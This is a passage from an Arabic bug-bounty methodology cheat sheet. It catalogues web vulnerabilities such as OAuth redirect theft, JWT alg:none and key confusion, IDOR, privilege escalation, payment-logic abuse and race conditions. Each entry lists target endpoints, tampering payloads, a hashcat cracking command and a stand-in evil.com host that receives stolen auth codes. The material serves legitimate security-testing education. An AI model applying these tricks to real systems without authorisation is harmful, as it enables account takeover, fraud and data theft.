  * **الميزات**: صفحة إعدادات الملف الشخصي ⬅️ الأمان ⬅️ تغيير كلمة المرور (`Settings -> Security -> Change Password`).
  * **المسارات والـ Endpoints**: `POST /api/user/change-password`, `PUT /api/v1/account/password`.
  * **الحيل المستهدفة**:
    * حذف حقل `current_password` أو `old_password` من طلب الـ JSON.
    * إرسال حقل الباسورد القديم فارغاً أو بقيم مثل `null` أو `true` أو `[]`.
    * إضافة معامل `user_id=105` لمعرف الضحية في طلب تغيير كلمة المرور.
* **📡 في الـ Request**: إرسال `{"new_password":"NewPass123!","confirm_password":"NewPass123!"}` بدون حقل كلمة السر القديمة.
* **📥 في الـ Response**: نجاح العملية واستجابة `200 OK` وتغيير الباسورد فوراً!
* **🔗 رابط الملف**: [[03-authentication-workflow/04-password-reset/change-password-flaws|change-password-flaws]]

---

### 24. OAuth Missing State & `redirect_uri` Theft
* **📖 التعريف**: غياب معامل `state` في تدفق OAuth مما يتيح شن هجوم CSRF لربط حساب خبيث بحساب الضحية، أو التلاعب بمعامل `redirect_uri` لتسريب كود المصادقة لخادم خارجي.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: أزرار تسجيل الدخول بواسطة أطراف ثالثة (Google, GitHub, Facebook, Apple, Microsoft, Okta).
  * **المسارات والأنماط**: روابط التفويض: `/oauth/authorize?client_id=...&redirect_uri=...&response_type=code`.
  * **السيناريوهات الميدانية**:
    * **Missing State**: رابط التفويض لا يحتوي على `state=` ⬅️ أنشئ رابط تفويض بحسابك وأرسله للضحية لربط هويتك بحسابه (OAuth Account Takeover).
    * **Redirect URI Manipulation**: استبدال `redirect_uri=https://target.com/callback` بروابط مثل `https://target.com.evil.com` أو `https://target.com/callback?url=https://evil.com`.
* **📡 في الـ Request**: مراقبة وتعديل رابط التفويض `GET /oauth/authorize?...`.
* **📥 في الـ Response**: إعادة توجيه الضحية تلقائياً إلى خادم المهاجم ومعه كود الدخول: `https://evil.com/?code=SECRET_AUTH_CODE`!
* **🔗 رابط الملف**: [[03-authentication-workflow/05-oauth-sso-and-jwt/oauth-state-and-redirect-uri|oauth-state-and-redirect-uri]]

---

### 25. JWT Unverified Signature & `alg: none`
* **📖 التعريف**: قيام السيرفر بفك وقراءة بيانات توكن الـ JWT دون التحقق من صحة التوقيع الرقمي (Signature)، أو قبوله لخوارزمية التوقيع الملغاة `"alg":"none"`.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: جميع واجهات الـ REST API والميكروسيرفس التي تستخدم ترويسة `Authorization: Bearer eyJ...`.
  * **تركيبة التوكن**: `Header.Payload.Signature`.
* **📡 في الـ Request**: فك تشفير التوكن في Burp أو عبر jwt.io:
  * تعديل الـ Header إلى: `{"alg": "none", "typ": "JWT"}` (وجرب: `"None"`, `"NONE"`, `"nOnE"`).
  * تعديل الـ Payload إلى: `{"user_id": 1, "role": "admin"}`.
  * حذف التوقيع بعد النقطة الثانية وترك النقطة موجودة: `eyJ...eyJ....`
* **📥 في الـ Response**: قبول السيرفر للتوكن وعودة الرد بـ `200 OK` مع صلاحيات إدارية كاملة!
* **🔗 رابط الملف**: [[03-authentication-workflow/05-oauth-sso-and-jwt/jwt-none-alg-and-signature|jwt-none-alg-and-signature]]

---

### 26. JWT Secret Cracking & Key Confusion (RS256 to HS256)
* **📖 التعريف**: استخدام سر ضعيف لتوقيع HMAC يسهل كسره ببرامج التخمين (Hashcat)، أو إجبار السيرفر على التحقق من التوكن بخوارزمية متماثلة (HS256) باستخدام المفتاح العام للسيرفر كمفتاح سري.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: تطبيقات تعتمد على توكنات JWT موقعة بخوارزمية HS256 (سر مشترك) أو RS256 (مفتاح عام/خاص).
  * **السيناريوهات**:
    * **Secret Cracking**: تشغيل `hashcat -m 16500 jwt.txt rockyou.txt` لكسر الكلمات الشهيرة مثل `secret`, `123456`, `jwt_secret`.
    * **Algorithm Confusion**: جلب المفتاح العام للسيرفر من مسار `/.well-known/jwks.json`، ثم تحويل خوارزمية التوكن إلى `HS256` وتوقيعه بنفس المفتاح العام للسيرفر!
* **📡 في الـ Request**: إرسال التوكن الموقع بالسر المكسور أو بالمفتاح العام عبر ترويسة `Authorization`.
* **📥 في الـ Response**: نجاح التحقق من التوقيع والوصول لأي حساب مستهدف في النظام.
* **🔗 رابط الملف**: [[03-authentication-workflow/05-oauth-sso-and-jwt/jwt-key-confusion-and-cracking|jwt-key-confusion-and-cracking]]

---

### 27. Refresh Token Lifecycle Bugs
* **📖 التعريف**: عدم تدوير أو إلغاء توكن التجديد (Refresh Token) بعد استخدامه، أو عدم ارتباطه بجهاز أو معرف المستخدم الأصلي، مما يتيح توليد جلسات لا نهائية.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: استدعاءات تجديد الجلسات التلقائية عند انتهاء الـ Access Token (كل 15 دقيقة).
  * **المسارات والـ Endpoints**: `POST /api/auth/refresh`, `POST /oauth/token` مع `grant_type=refresh_token`.
  * **الحيل المستهدفة**:
    * إعادة استخدام نفس الـ Refresh Token مئات المرات دون أن يتم حرقه.
    * إرسال Refresh Token صادر لحساب مستخدم عادي مع التلاعب بمعرف المستخدم `user_id=1` في الطلب.
* **📡 في الـ Request**: `POST /api/auth/refresh` مع إرسال نفس قيمة `refresh_token` مراراً.
* **📥 في الـ Response**: استمرار السيرفر في توليد Access Tokens جديدة صالحة للاستخدام بلا توقف!
* **🔗 رابط الملف**: [[03-authentication-workflow/05-oauth-sso-and-jwt/refresh-token-lifecycle-bugs|refresh-token-lifecycle-bugs]]

---

### 28. User Enumeration & Data Leaks
* **📖 التعريف**: كشف الحسابات المسجلة في الموقع بسبب تباين رسائل الخطأ أو أوقات الاستجابة في بوابات الدخول والاستعادة.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: شاشات تسجيل الدخول، استعادة كلمة المرور، ونقاط نهاية التحقق من توفر اسم المستخدم أو البريد (`Check Username Availability`).
  * **المسارات والـ Endpoints**: `/api/users/check`, `/forgot-password`, `/login`.
* **📡 في الـ Request**: إرسال بريد مستخدم مسجل مسبقاً ومقارنته ببريد وهمي غير موجود.
* **📥 في الـ Response**:
  * اختلاف نصي: `"User exists"` أو `"Password incorrect"` للإيميل الحقيقي، مقابل `"User not found"` للوهمي.
  * اختلاف زمني (Timing Attack): استجابة الإيميل الحقيقي تستغرق 500ms (بسبب تشغيل خوارزمية تشفير الباسورد bcrypt) بينما الوهمي يستغرق 50ms!
* **🔗 رابط الملف**: [[03-authentication-workflow/reference/web-user-enumeration-bugs|كشف المستخدمين]]

---

## 3️⃣ 🛡️ ثغرات الصلاحيات والتحكم بالوصول (IDOR / BOLA, BFLA & PrivEsc)

### 29. IDOR / BOLA — Numeric & Path Tampering
* **📖 التعريف**: فشل السيرفر في التحقق من أن المستخدم صاحب الطلب يملك الصلاحية للوصول للمورد المطلوب عبر المعرف الرقمي في المسار، مما يتيح قراءة أو تعديل أو حذف بيانات أي مستخدم.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: الفواتير، الرسائل الخاصة، العقود والمستندات، الطلبات، تذاكر الدعم، وتعديل العناوين.
  * **المسارات والـ Endpoints**:
    * `/api/v1/invoices/{id}`
    * `/api/users/{id}/profile`
    * `/api/orders/{id}/download-pdf`
    * `/api/messages/{id}`
    * `/api/tickets/{ticket_id}`
  * **أسماء المعاملات**: `id=`, `user_id=`, `account_id=`, `order_id=`, `doc_id=`, `invoice_id=`, `profile_id=`.
* **📡 في الـ Request**: استبدال رقم المورد الخاص بك برقم أصغر أو أكبر منه بواحد: `GET /api/invoices/105` ⬅️ `104`.
* **📥 في الـ Response**: كود `200 OK` وعودة وثيقة أو فاتورة أو بيانات تخص مستخدماً آخر بالكامل!
* **🔗 رابط الملف**: [[04-authorization-and-access-control/01-idor-and-bola/path-and-numeric-id-tampering|path-and-numeric-id-tampering]]

---

### 30. IDOR via UUID / GUID Leaks
* **📖 التعريف**: صعوبة تخمين معرّفات الـ UUID يتم حلها باستخراج UUID الضحية من استجابات عامة أخرى (مثل التعليقات أو الصور أو مشاركة الملفات) واستخدامه في المسارات الخاصة المحمية.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: التطبيقات الحديثة التي تستخدم معرّفات UUID v1 أو v4 بدلاً من الأرقام التسلسلية.
  * **أماكن تسريب الـ UUID للضحية**:
    * رابط الصورة الرمزية للمستخدم (Avatar URL).
    * استجابات التعليقات العامة والمنشورات (`author_id`).
    * ملفات الجافاسكريبت أو استجابات البحث العام.
    * إذا كان المعرف من نوع **UUID v1**: فهو معتمد على الوقت وعنوان MAC ويمكن توليد المعرفات المجاورة برمجياً!
* **📡 في الـ Request**: `DELETE /api/v1/projects/{VICTIM_LEAKED_UUID}` باستخدام توكن حسابك.
* **📥 في الـ Response**: نجاح حذف أو قراءة مشروع الضحية واستجابة `200 OK`!
* **🔗 رابط الملف**: [[04-authorization-and-access-control/01-idor-and-bola/uuid-and-guid-leak-exploits|uuid-and-guid-leak-exploits]]

---

### 31. IDOR via HTTP Method Swapping & HPP
* **📖 التعريف**: تجاوز حماية الـ IDOR بتغيير نوع طلب HTTP أو تلويث المعاملات بإرسال المعرف مرتين لخداع فلاتر الفحص.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: مسارات الـ API المحمية ضد `GET` ولكن المطور نسي حمايتها عند طلبها بطرق أخرى، أو الأنظمة التي تقبل مدخلات متعددة لنفس المعامل.
  * **الحيل المستهدفة**:
    * تبديل الطرق: `GET /api/user/105` (ممنوع 403) ⬅️ جرب: `POST /api/user/105` أو `PUT` أو `PATCH`.
    * تلويث المعاملات (HPP): `GET /api/user?id=MY_ID&id=VICTIM_ID`.
    * مصفوفات JSON: إرسال `{"id": [MY_ID, VICTIM_ID]}` أو `{"id": {"id": VICTIM_ID}}`.
* **📡 في الـ Request**: تعديل طريقة الطلب أو تكرار المعامل في Burp Repeater.
* **📥 في الـ Response**: تخطي فحص الصلاحية وعودة بيانات المستخدم الآخر (`200 OK`)!
* **🔗 رابط الملف**: [[04-authorization-and-access-control/01-idor-and-bola/method-swapping-and-pollution|method-swapping-and-pollution]]

---

### 32. BFLA — Admin Endpoint Access
* **📖 التعريف**: تمكن مستخدم عادي من تنفيذ وظائف حساسة مخصصة للمدير بسبب غياب التحقق من مستوى الوظيفة (Function Level).
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: لوحات الإدارة، تصدير قواعد البيانات، حذف المستأجرين، تفعيل الاشتراكات، وتعديل إعدادات النظام.
  * **المسارات والـ Endpoints**:
    * `/api/admin/users/export`
    * `/api/v1/system/backup`
    * `/api/admin/tenants/{id}/disable`
    * `/api/v1/config/payment-gateways`
    * `/manage/audit-logs`
* **📡 في الـ Request**: إرسال طلب إلى الرابط الإداري باستخدام توكن أو كوكي مستخدم عادي غير مصرح له.
* **📥 في الـ Response**: استجابة `200 OK` وتنفيذ العملية الإدارية بنجاح بدلاً من كود `403 Forbidden`!
* **🔗 رابط الملف**: [[04-authorization-and-access-control/02-bfla-broken-function-level/admin-endpoint-access|admin-endpoint-access]]

---

### 33. BFLA via HTTP Verb & Header Override
* **📖 التعريف**: تجاوز فحص الصلاحيات على المسارات الإدارية المحمية باستخدام ترويسات التجاوز أو تبديل الطرق لخداع جدران الحماية والبروكسي.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: مسارات الإدارة المحجوبة بواسطة جدار الحماية (WAF) أو قواعد Nginx.
  * **الترويسات المستهدفة**:
    * `X-Original-URL: /admin/users/delete`
    * `X-Rewrite-URL: /admin/settings`
    * `X-Forwarded-Prefix: /admin`
    * `X-HTTP-Method-Override: DELETE` (أو `PUT` / `PATCH`)
* **📡 في الـ Request**: طلب مسار عادي مسموح به `POST /public/ping` مع ترويسة `X-Original-URL: /admin/users/10/delete`.
* **📥 في الـ Response**: تجاوز الجدار الناري وقيام السيرفر الخلفي بتنفيذ أمر الحذف الإداري!
* **🔗 رابط الملف**: [[04-authorization-and-access-control/02-bfla-broken-function-level/http-verb-and-header-override|http-verb-and-header-override]]

---

### 34. Vertical Privilege Escalation
* **📖 التعريف**: ترقية المستخدم العادي لنفسه ليحصل على صلاحيات مدير النظام الكاملة داخل نفس المنظمة أو النظام.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: نماذج تعديل الحساب، دعوة أعضاء جدد إلى الفريق، واختيار خطة الاشتراك.
  * **المسارات والـ Endpoints**: `PUT /api/user/profile`, `POST /api/team/invite`, `PATCH /api/subscription`.
  * **الحيل الميدانية**:
    * دعوة إيميل آخر تملكه ومنحه دور `Admin` من حساب لا يملك صلاحية تعيين المدراء.
    * إرسال معلمات الصلاحية المخفية: `{"role": "admin", "permissions": ["all"]}` في طلب تعديل الملف الشخصي.
* **📡 في الـ Request**: `PUT /api/v1/users/me` مع إضافة حقول الصلاحيات داخل JSON.
* **📥 في الـ Response**: تحول صلاحيات الحساب وظهور خيارات ولوحات الإدارة في الواجهة!
* **🔗 رابط الملف**: [[04-authorization-and-access-control/03-privilege-escalation/vertical-privilege-escalation|vertical-privilege-escalation]]

---

### 35. Horizontal Privilege Escalation
* **📖 التعريف**: سيطرة مستخدم عادي على صلاحيات وحسابات مستخدمين آخرين يملكون نفس مستوى الصلاحية داخل النظام.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: العمليات التشاركية، تعديل إعدادات المشروعات المشتركة، وقراءة رسائل الزملاء.
  * **المسارات والـ Endpoints**: `/api/team/members/{id}`, `/api/workspace/switch`.
  * **المعاملات**: تغيير `user_id` أو `employee_id` في استدعاءات تعديل ساعات العمل أو الإجازات أو الحسابات البنكية للموظفين الآخرين.
* **📡 في الـ Request**: تعديل معامل المعرف في طلبات تعديل الإعدادات أو استرجاع البيانات.
* **📥 في الـ Response**: نجاح تعديل إعدادات الحساب أو تغيير بيانات زميلك في النظام!
* **🔗 رابط الملف**: [[04-authorization-and-access-control/03-privilege-escalation/horizontal-privilege-escalation|horizontal-privilege-escalation]]

---

### 36. Cross-Tenant Cloud PrivEsc
* **📖 التعريف**: كسر العزل بين الشركات والمنظمات المختلفة في تطبيقات الـ SaaS السحابية المشتركة.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: تطبيقات الشركات متعددة العملاء (Multi-Tenant SaaS)، مثل أنظمة إدارة الموارد البشرية، المتاجر الإلكترونية المشتركة، ومنصات إدارة المشروعات (مثل Jira / Slack Clones).
  * **المعاملات والترويسات المستهدفة**:
    * `X-Tenant-ID: Company_B`
    * `X-Organization-ID: 999`
    * `org_id=999`, `tenant_id=company_b`, `account_uuid=...`
* **📡 في الـ Request**: تعديل ترويسة أو باراميتر المنظمة في طلبات قراءة الموظفين أو الفواتير.
* **📥 في الـ Response**: عودة فواتير ومستخدمي شركة أخرى بالكامل من داخل حساب شركتك!
* **🔗 رابط الملف**: [[04-authorization-and-access-control/03-privilege-escalation/cross-tenant-cloud-privesc|cross-tenant-cloud-privesc]]

---

## 4️⃣ 🧠 ثغرات منطق الأعمال، الأسعار، وسباق التزامن (Business Logic & Race Conditions)

### 37. Negative Price, Zero Amount & Negative Quantity
* **📖 التعريف**: إهمال السيرفر للتحقق من أن الأسعار والكميات أرقام موجبة، مما يتيح الشراء بالمجان أو إنقاص الفاتورة.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: سلة المشتريات، شحن الرصيد، وخطوات الدفع (`/checkout`, `/cart/add`).
  * **المسارات والـ Endpoints**: `/api/cart/items`, `/api/checkout/process`, `/api/wallet/deposit`.
  * **الحيل الميدانية**:
    * إرسال سعر سالب: `{"price": -50}`.
    * إرسال سعر صفري أو ضئيل جداً: `{"price": 0.0001}`.
    * إضافة منتج سعره $100 بكمية `1`، ثم إضافة منتج آخر بكمية `-1` لخصم قيمته من الفاتورة الإجمالية!
* **📡 في الـ Request**: تعديل حقول `price`, `amount`, `quantity` داخل طلب إضافة المنتج أو السداد.
* **📥 في الـ Response**: حساب الفاتورة الإجمالية كـ `$0` وتأكيد عملية الشراء مجاناً!
* **🔗 رابط الملف**: [[05-business-logic-and-workflows/01-financial-and-payment-logic/negative-price-and-zero-amount|negative-price-and-zero-amount]]

---

### 38. Currency Mismatch & Decimal Rounding
* **📖 التعريف**: استغلال ثبات الرقم العددي مع تغيير رمز العملة لعملة رخيصة جداً، أو استغلال كسور السنتات.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: المتاجر العالمية التي تدعم الدفع بعملات متعددة واختيار العملة من القائمة المنسدلة.
  * **المسارات والـ Endpoints**: `POST /api/payment/create-charge`, `POST /api/order/pay`.
  * **أسماء المعاملات**: `currency=USD`, `currency_code=EUR`.
  * **الحيل**:
    * استبدال `USD` بعملات منخفضة القيمة جداً مثل الين الياباني `JPY` أو الفرنك `VND` دون إعادة حساب السعر (دفع 100 ين بدلاً من 100 دولار).
    * استغلال التقريب: شراء كميات ضخمة بأجزاء السنت مثل `$0.004` ليتم تقريبها لصفر سنت في الحسابات الفردية.
* **📡 في الـ Request**: تغيير معامل `{"currency": "JPY"}` في طلب الدفع الموجه لبوابة الدفع (Stripe / PayPal).
* **📥 في الـ Response**: قبول الدفع وتفعيل المنتج الذي سعره 100 دولار بـ 100 ين فقط!
* **🔗 رابط الملف**: [[05-business-logic-and-workflows/01-financial-and-payment-logic/currency-mismatch-and-rounding|currency-mismatch-and-rounding]]

---

### 39. Refund Abuse & Balance Inflation
* **📖 التعريف**: إساءة استخدام ميزة استرداد الأموال لشحن المحفظة بأكثر من المبلغ المدفوع أصلاً.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: إلغاء الطلبات واسترداد الأموال إلى رصيد المحفظة داخل الموقع (`Store Credit / Wallet`).
  * **المسارات والـ Endpoints**: `/api/orders/{id}/cancel`, `/api/refund/request`.
  * **السيناريوهات**:
    * شراء منتج باستخدام كود خصم (دفع $70 بدلاً من $100)، ثم طلب استرداد الأموال فيقوم السيرفر بإرجاع السعر الأصلي الكامل ($100) للمحفظة!
    * استرداد مكرر عبر إرسال الطلب عدة مرات بالتوازي.
* **📡 في الـ Request**: طلب إلغاء المنتج واسترداد قيمته بعد تطبيق خصومات أو كوبونات.
* **📥 في الـ Response**: مضاعفة رصيد المحفظة بأموال مجانية قابلة للشراء أو السحب البنكي!
* **🔗 رابط الملف**: [[05-business-logic-and-workflows/01-financial-and-payment-logic/refund-and-balance-abuse|refund-and-balance-abuse]]

---

### 40. Multi-Step Workflow & Checkout Skipping
* **📖 التعريف**: عدم تحقق الخطوة النهائية من إتمام الخطوات السابقة، مما يسمح بالانتقال لتأكيد الطلب مباشرة دون دفع.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: تدفقات الشراء متعددة المراحل:
    * الخطوة 1: اختيار المنتج وتحديد العنوان (`/checkout/step1`)
    * الخطوة 2: الدفع وإدخال البطاقة (`/checkout/step2-pay`)
    * الخطوة 3: تأكيد الطلب والشحن (`/checkout/step3-success`)
* **📡 في الـ Request**: إرسال طلب الخطوة النهائية `POST /checkout/complete` فوراً بعد الخطوة الأولى دون المرور بطلب الدفع.
* **📥 في الـ Response**: استجابة `200 Order Confirmed` وتأكيد شحن المنتج دون دفع أي مال!
* **🔗 رابط الملف**: [[05-business-logic-and-workflows/02-workflow-and-state-machine/multi-step-checkout-skipping|multi-step-checkout-skipping]]

---

### 41. Order Status Parameter Tampering
* **📖 التعريف**: ثقة السيرفر بحالة الطلب التي يرسلها المتصفح بدلاً من تحديدها بناءً على إشعار بوابة الدفع البنكية.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: استدعاءات تحديث السلة وحفظ الطلب وصفحة العودة من بنك الدفع (Payment Return URL).
  * **المسارات والـ Endpoints**: `PUT /api/orders/{id}`, `POST /api/payment/callback`.
  * **أسماء الحقول والمعاملات**:
    * `"status": "paid"`
    * `"payment_status": "completed"`
    * `"is_paid": true`
    * `"transaction_status": "success"`
* **📡 في الـ Request**: تعديل حقل الحالة في الطلب قبل إرساله للسيرفر.
* **📥 في الـ Response**: تحول حالة الطلب في قاعدة البيانات إلى "مدفوع ومكتمل" دون إشعار البنك!
* **🔗 رابط الملف**: [[05-business-logic-and-workflows/02-workflow-and-state-machine/order-status-parameter-tampering|order-status-parameter-tampering]]

---

### 42. Action Replay & Undo Flaws
* **📖 التعريف**: إعادة إرسال طلب المكافأة أو الخصم عدة مرات، أو إلغاء جزء من المعاملة مع الاحتفاظ بالامتياز.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: بطاقات الهدايا، مكافآت الترحيب، حزم المنتجات المخفضة (Bundles)، واسترداد النقاط.
  * **السيناريوهات**:
    * شراء حزمة تتكون من لابتوب + شاحن بخصم 50%، ثم إلغاء اللابتوب والاحتفاظ بالشاحن المجاني.
    * إعادة إرسال طلب إضافة الهدية الترحيبية عبر Repeater لتضاف عدة مرات.
* **📡 في الـ Request**: إعادة إرسال طلب تفعيل الهدية عبر Burp Repeater عدة مرات متتالية.
* **📥 في الـ Response**: نزول الرصيد والهدية في الحساب مع كل إعادة إرسال للطلب!
* **🔗 رابط الملف**: [[05-business-logic-and-workflows/02-workflow-and-state-machine/action-replay-and-undo-flaws|action-replay-and-undo-flaws]]

---

### 43. Coupon Stacking & Reapplication
* **📖 التعريف**: غياب التحقق من استخدام الكوبون مسبقاً أو إمكانية تكديس نفس كود الخصم عدة مرات في السلة.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: خانة إدخال كود الخصم في سلة المشتريات (`Apply Promo Code`).
  * **المسارات والـ Endpoints**: `POST /api/cart/apply-coupon`, `POST /api/v1/coupons/redeem`.
  * **المعاملات**: `coupon=SAVE20`, `promo_code=DISCOUNT10`.
  * **الحيل**:
    * إرسال نفس الكوبون مرتين متتاليتين في الطلب.
    * فتح سلتين في متصفحين وتطبيق الكوبون فيهما معاً.
* **📡 في الـ Request**: تكرار استدعاء `POST /api/cart/apply-coupon` بنفس الكوبون.
* **📥 في الـ Response**: انخفاض السعر بنسبة الخصم في كل مرة حتى يصل إلى الصفر!
* **🔗 رابط الملف**: [[05-business-logic-and-workflows/03-coupons-referrals-and-rewards/coupon-reapplication-and-stacking|coupon-reapplication-and-stacking]]

---

### 44. Self-Referral & Infinite Points
* **📖 التعريف**: إمكانية استخدام رابط الإحالة الخاص بحسابك لإنشاء حسابات جديدة وهمية تمنح حسابك الأصلي مكافآت ورصيداً مجانياً.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: برامج "ادعُ صديقاً واربح رصيداً" (`Referral & Loyalty Rewards`).
  * **المسارات والـ Endpoints**: `/register?ref=MY_CODE`, `/api/referral/claim`.
  * **الحيل**:
    * التسجيل ببريد إلكتروني وهمي (أو إيميل مؤقت) باستخدام كود الإحالة الخاص بك لكسب المكافأة.
    * إجراء عملية شراء بالحساب الجديد لكسب بونص الإحالة، ثم إلغاء الطلب واسترداد أموالك مع بقاء بونص الإحالة في حسابك الأصلي!
* **📡 في الـ Request**: إنشاء حسابات عبر الـ API بكود الإحالة وإتمام الشروط الصورية.
* **📥 في الـ Response**: تراكم نقاط المكافآت والرصيد المجاني في حسابك الرئيسي بلا حدود!
* **🔗 رابط الملف**: [[05-business-logic-and-workflows/03-coupons-referrals-and-rewards/self-referral-and-infinite-points|self-referral-and-infinite-points]]

---

### 45. Single-Packet HTTP/2 Race Condition
* **📖 التعريف**: إرسال 20 إلى 30 طلباً متزامناً في رزمة TCP واحدة (Microsecond Timing) لاستغلال الفجوة الزمنية بين فحص الرصيد وخصمه في قاعدة البيانات.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: عمليات السحب المالي، صرف بطاقات الهدايا، تطبيق كوبونات الخصم لمرة واحدة، والتصويت.
  * **البيئة المستهدفة**: قواعد البيانات التي تفتقر للأقفال الصارمة (`Database Row Locks / Transactions`).
* **📡 في الـ Request**: في Burp Suite Repeater:
  * اجمع 20 طلباً متطابقاً لسحب $100 في مجموعة (Tab Group).
  * اختر طريقة الإرسال: `Send group in parallel (HTTP/2 Single-Packet Attack)`.
* **📥 في الـ Response**: قبول السيرفر لجميع الطلبات في نفس اللحظة (مثلاً سحب $100 ثلاث مرات مع أن رصيدك $100 فقط)!
* **🔗 رابط الملف**: [[05-business-logic-and-workflows/04-race-conditions-and-concurrency/single-packet-http2-race|single-packet-http2-race]]

---

### 46. Double Spend & Concurrent Limit Bypass
* **📖 التعريف**: صرف نفس بطاقة الهدية أو تجاوز حدود الاستخدام عبر إرسال طلبات متزامنة في نفس اللحظة.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: بطاقات الهدايا (Gift Cards)، أكواد التفعيل لمرة واحدة، وحدود الرفع المجاني (Free Tier Limits).
  * **المسارات والـ Endpoints**: `POST /api/giftcard/redeem`, `POST /api/voucher/use`.
* **📡 في الـ Request**: إرسال طلبي صرف لنفس كود بطاقة الهدية في نافذتين متزامنتين في أجزاء من الثانية.
* **📥 في الـ Response**: شحن رصيد البطاقة مرتين في حسابين مختلفين في نفس الثانية (`Double Spending`)!
* **🔗 رابط الملف**: [[05-business-logic-and-workflows/04-race-conditions-and-concurrency/coupon-giftcard-double-spend|coupon-giftcard-double-spend]]

---

## 5️⃣ 🚀 ثغرات واجهات الـ API والويب الحديث (API, GraphQL & Modern Web)

### 47. Improper Inventory & Shadow APIs
* **📖 التعريف**: بقاء إصدارات API قديمة أو تجريبية غير موثقة على السيرفر بدون تطبيق آليات الحماية الحديثة.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: استدعاءات الـ REST API التي تحتوي أرقام إصدارات في المسار أو الترويسات.
  * **المسارات والأنماط البديلة**:
    * استبدال `/api/v3/users` بـ `/api/v1/users` أو `/api/v2/users`
    * استبدال المسار بـ `/api/beta/*`, `/api/dev/*`, `/api/internal/*`, `/api/private/*`, `/api/test/*`
    * فحص ملفات توثيق الـ API المتروكة: `/swagger.json`, `/openapi.json`, `/api-docs`.
* **📡 في الـ Request**: تغيير رقم الإصدار أو استدعاء مسار قديم في Burp.
* **📥 في الـ Response**: عودة استجابة `200 OK` لإصدار قديم يفتقر لـ Rate Limit أو مصادقة أو يحتوي ثغرات SQLi قديمة!
* **🔗 رابط الملف**: [[06-api-and-modern-web/01-rest-api/hidden-routes-and-versioning|hidden-routes-and-versioning]]

---

### 48. Mass Assignment
* **📖 التعريف**: ربط كائن JSON القادم من العميل مباشرة بخصائص النموذج في قاعدة البيانات دون تقييد الحقول المقبولة.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: إنشاء وتعديل الحسابات، تحديث بيانات المشروعات، ونماذج الاشتراك عبر الـ API.
  * **المسارات والـ Endpoints**: `POST`, `PUT`, `PATCH` على مسارات الـ API مثل `/api/v1/users/me`, `/api/v1/accounts/{id}`.
  * **الحقول المخفية الشهيرة**:
    * `"is_admin": true`, `"role": "admin"`, `"permissions": ["*"]`
    * `"email_verified": true`, `"is_active": true`
    * `"credit": 10000`, `"balance": 5000`, `"discount_rate": 0.5`
* **📡 في الـ Request**: إضافة الحقول الحساسة داخل كائن الـ JSON المرسل في الطلب.
* **📥 في الـ Response**: استجابة `200 OK` وحفظ الخاصية الجديدة في قاعدة البيانات وتحديث الصلاحيات!
* **🔗 رابط الملف**: [[06-api-and-modern-web/01-rest-api/mass-assignment-json-injection|mass-assignment-json-injection]]

---

### 49. Excessive Data Exposure & BOPLA
* **📖 التعريف**: إرجاع السيرفر لجميع حقول الكائن الحساسة في رد الـ JSON معتمداً على الواجهة الأمامية لإخفائها.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: استدعاءات قراءة البيانات (`GET /api/users/me`, `GET /api/orders`, `GET /api/comments`).
  * **المسارات والـ Endpoints**: أي مسار API يعيد تفاصيل كائنات.
  * **ما تبحث عنه في الرد**:
    * كلمات السر المشفرة: `"password_hash": "..."`
    * مفاتيح الـ API والتوكنات: `"api_key": "...", "stripe_token": "..."`
    * بيانات حساسة شخصية لمستخدمين آخرين: `"ssn": "...", "phone": "...", "internal_notes": "..."`
* **📡 في الـ Request**: طلب عادي جداً لقراءة بيانات صفحة معينة في التطبيق.
* **📥 في الـ Response**: فحص الرد الخام في Burp Suite وقراءة حقول حساسة لا تظهر إطلاقاً في واجهة الموقع!
* **🔗 رابط الملف**: [[06-api-and-modern-web/01-rest-api/excessive-data-exposure|excessive-data-exposure]]

---

### 50. Secondary-Context Path Traversal (CSPT)
* **📖 التعريف**: حقن رموز المسار `../` داخل معامل في الواجهة الأمامية لتغيير مسار طلب الـ API الداخلي الذي يرسله التطبيق.
* **🎯 أين تجدها بالتفصيل؟**:
  * **الميزات**: تطبيقات SPA (React / Vue / Angular) التي تقرأ معرّفاً من الرابط وتستدعي به الـ API الداخلي.
  * **الكود المعرض للخطر في الـ Frontend**:
    ```javascript
    const id = new URLSearchParams(window.location.search).get('id');
    fetch('/api/v1/posts/' + id);
    ```
  * **السيناريو**: فتح الرابط: `https://target.com/view?id=../../admin/users`، فيقوم المتصفح بطلب `/api/v1/admin/users` نيابة عنك!
* **📡 في الـ Request**: طلب المتصفح للرابط مع حقن `../` في المعامل.
* **📥 في الـ Response**: استجابة المتصفح بتحميل بيانات المسار الداخلي الإداري وسرقة بياناته!
* **🔗 رابط الملف**: [[06-api-and-modern-web/01-rest-api/secondary-context-and-cspt|secondary-context-and-cspt]]

---

### 51. GraphQL Introspection Schema Leak
* **📖 التعريف**: ترك ميزة الاستعلام الداخلي مفعلة في بيئة الإنتاج مما يسمح بتحميل هيكل قاعدة البيانات بالكامل.
* **🎯 أين تجدها بالتفصيل؟**:
